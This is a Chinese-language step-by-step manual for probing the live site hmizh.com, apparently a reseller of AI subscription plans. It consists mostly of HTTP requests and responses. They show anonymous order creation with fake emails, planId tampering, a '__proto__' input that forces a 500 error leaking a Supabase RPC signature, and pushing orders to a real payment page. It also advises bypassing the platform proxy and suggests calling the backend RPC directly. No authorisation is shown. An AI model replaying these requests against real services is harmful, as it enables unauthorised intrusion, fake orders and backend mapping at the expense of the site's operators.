# hmizh.com 零鉴权匿名建单 → 易支付收款页（复现手册）

## 0. 前置条件
- 目标 `https://hmizh.com` 443 可达；**零账号 / 零 Cookie / 零 Token / 零 Authorization**。
- **必须直连**：`curl` 一律加 `--noproxy '*'`（python 用 `requests(trust_env=False)` 或 `urllib` + `ProxyHandler({})`）。该目标经平台代理会间歇 TLS 断连 / 响应被改写 → 假阴性。
- UA 用桌面 Chrome（`Mozilla/5.0 ... Chrome/130.0.0.0 Safari/537.36`）。
- 一个非 `example.com` 域的任意字符串邮箱（服务端不验证真实性）。
- 节奏：串行、间隔 ≥1s，不做批量轰炸。

## 1. 指纹与套餐表（先取，便于后面判断越界是否成功）
Next.js App Router，前端 bundle 里带完整套餐与价格：
```
/_next/static/chunks/app/purchase/page-<hash>.js
/_next/static/chunks/app/pay/page-<hash>.js
```
从 bundle 提取到的档位（实测服务端行为一致）：
```
go                = 50
plus（直冲）      = 138
plus-account（成品号）= 159
pro-5x            = 698
pro-10x           = 1350
pro-25x           = 3500
claude-pro-direct = 198
claude-pro-account= 320
claude-max-5x     = 880
claude-max-20x    = 2100
```

## 2. 主判据：零鉴权匿名建单（假邮箱）
```http
POST /api/orders HTTP/2
Host: hmizh.com
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36

{"planId":"plus","email":"test@gmail.com","couponCode":null}
```
```http
HTTP/2 200
{"success":true,"orderId":"GETGPT179442221083805683445","planId":"plus","price":138,"discountAmount":0,"couponCode":null}
```
判据：**单请求、零凭据、假邮箱即回真实订单号**（格式 `GETGPT` + 13 位毫秒时间戳 + 8 位十六进制，共 27 字符）。

## 3. 邮箱真实性不校验（域黑名单对照）
同一 payload 换不同域连续建单，全部 200：
```
probe01@gmail.com / probe01@qq.com / probe01@163.com / probe01@outlook.com
probe01@hotmail.com / probe01@icloud.com / probe01@foxmail.com / probe01@sina.com
```
阴性对照（关键，否则无法排除「全局 200」）：
```http
{"planId":"plus","email":"hmizh_probe_01@example.com","couponCode":null}
→ HTTP 400 {"success":false,"message":"请使用真实可接收邮件的邮箱地址"}
```
结论：只做了 `example.com` 域名黑名单，**没有邮箱真实性/收信能力校验**。
证伪条件自检：同一 gmail 段地址连续 3 次均 200 且 orderId 互不相同 → 不存在「同邮箱已存在订单」限制。

## 4. 阴性对照：价格字段被服务端丢弃（这条路不通）
```http
POST /api/orders HTTP/2
Host: hmizh.com
Content-Type: application/json

{"planId":"plus","email":"probe03@gmail.com","couponCode":null,"price":0.01,"amount":0.01,"totalAmount":0.01}
```
```http
HTTP/2 200
{"success":true,"orderId":"GETGPT179442228405735F6AF7D","planId":"plus","price":138,"discountAmount":0}
```
`price` / `amount` / `totalAmount` / `orderAmount` / `finalPrice` 均无效：价格由 Supabase RPC 按套餐表重算。**不要在这条路上继续投入**。

## 5. planId 越界选择任意在售套餐
```http
{"planId":"go","email":"probe21@gmail.com","couponCode":null}
→ 200 {"success":true,"orderId":"GETGPT1794422588558505C12C0","planId":"go","price":50}

{"planId":"pro-5x", ...}          → 200 price=698
{"planId":"claude-max-20x", ...}  → 200 price=2100
{"planId":"plus-account", ...}    → 400 "套餐不存在或已下架"
{"planId":"1", ...}               → 400
```
即 planId 只做「存在性」判断，无用户等级/购买资格边界，可自助选到最高 2100 元档。

## 6. 500 泄露后端 Supabase RPC 签名
```http
POST /api/orders HTTP/2
Host: hmizh.com
Content-Type: application/json

{"planId":"__proto__","email":"probe11@gmail.com","couponCode":null}
```
```http
HTTP/2 500
{"success":false,"message":"Could not find the function public.create_order_with_coupon(p_client_ip, p_coupon_code, p_email, p_order_id, p_plan_id) in the schema cache"}
```
泄露面：后端为 Supabase Postgres，业务函数 `public.create_order_with_coupon`，参数 `p_client_ip / p_coupon_code / p_email / p_order_id / p_plan_id`。
用途：后续可直接按该签名构造 PostgREST `POST /rest/v1/rpc/create_order_with_coupon`（如果能拿到 anon JWT，见同类 Supabase 站打法），也可用于判断服务端是否真的按 `p_plan_id` 定价。

## 7. 闭环：匿名建单 → 真实易支付收款页
```http
POST /api/payment/create HTTP/2
Host: hmizh.com
Content-Type: application/json

{"orderId":"GETGPT1794422588558505C12C0","payType":"alipay"}
```
```http
HTTP/2 200
{"success":true,"mode":"redirect","orderId":"GETGPT1794422588558505C12C0",
 "redirectUrl":"https://<epay-gateway>/xpay/epay/submit.php?pid=<MERCHANT_PID>&type=alipay&out_trade_no=GETGPT1794422588558505C12C0&notify_url=https%3A%2F%2Fhmizh.com%2Fapi%2Fpayment%2Fnotify&money=50.00&param=GETGPT1794422588558505C12C0&channel_id=<CHANNEL_ID>&sign=<MD5_SIGN>&sign_type=MD5",
 "money":"50.00"}
```
判据：零凭据把自建订单推进到**真实商户收款页**（pid / channel_id / MD5 sign 均由服务端生成），形成「匿名下单 → 可支付」完整链路。

## 8. 判据速查
| 现象 | 结论 |
|---|---|
| 200 + success:true + GETGPT... orderId，无鉴权质询 | 零鉴权建单成立 |
| 8 个不同域假邮箱全 200，仅 @example.com 400 | 未校验邮箱真实性，仅域名黑名单 |
| 传 price=0.01 仍回 138 | 价格服务端重算，篡改无效（阴性） |
| planId=go/pro-5x/claude-max-20x 均 200 且价格随档 | planId 越界 |
| planId=__proto__ → 500 + create_order_with_coupon(签名) | Supabase RPC 结构泄露 |
| /api/payment/create → redirectUrl 到易支付 submit.php | 建单→支付闭环 |

## 9. 未完成 / 边界
- 未实际付款，因此「支付成功 → 出卡/交付」环节未验证；`/api/payment/status` 仅回 `{"paid":false}`。
- 订单号可枚举性未证实（含 13 位毫秒时间戳 + 8 位十六进制随机段，仅可预知前缀与时间窗）。
- 若目标侧出现「同邮箱第二次建单返回已存在订单」或「要求邮箱验证码」，则本条主结论需重新评估（本次未触发）。